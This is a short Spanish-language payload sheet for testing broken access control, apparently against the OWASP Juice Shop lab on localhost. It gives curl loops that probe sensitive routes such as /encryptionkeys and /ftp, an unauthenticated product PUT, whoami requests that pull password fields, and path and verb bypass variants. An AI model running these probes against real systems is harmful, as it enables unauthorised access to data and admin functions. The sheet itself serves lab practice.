# Payloads — broken-access-control

Repite cada petición en tres estados: **sin token**, **usuario A** y **rol legítimo**.

```bash
BASE=http://localhost:3000
for ruta in /api/Users /rest/user/authentication-details /rest/order-history/orders \
            /rest/admin/application-configuration /metrics /support/logs /encryptionkeys /ftp; do
  a=$(curl -s -o /dev/null -w '%{http_code}' "$BASE$ruta")
  u=$(curl -s -o /dev/null -w '%{http_code}' "$BASE$ruta" -H "Authorization: Bearer $TA")
  printf '%-45s anon=%s user=%s\n' "$ruta" "$a" "$u"
done
```
Un 200 no basta: la SPA responde 200 a rutas inexistentes. Comprueba el cuerpo.

## Modificar producto sin autenticación
`PUT /api/Products/:id` no lleva `isAuthorized`. Prueba reversible: reenvía el
**mismo** valor que ya tiene.
```bash
P=$(curl -s "$BASE/api/Products/1" | jq .data.price)
curl -s -X PUT "$BASE/api/Products/1" -H 'Content-Type: application/json' -d "{\"price\":$P}" | jq .status
```

## Exceso de datos en whoami
```bash
curl -s "$BASE/rest/user/whoami?fields=id,email,password" -H "Cookie: token=$TA" | jq .
curl -s "$BASE/rest/user/whoami?callback=cb" -H "Cookie: token=$TA"     # JSONP
```

## Rutas ocultas de la SPA
`/#/administration`, `/#/accounting`, `/#/score-board`. Que carguen no es el bug:
mira qué devuelven las APIs que consumen.

## Variantes de bypass
| Técnica | Ejemplo |
|---|---|
| Verbo distinto | `GET` protegido, `PUT` no |
| Mayúsculas / barra final | `/API/Users`, `/api/Users/` |
| Codificación | `/api/%55sers` |
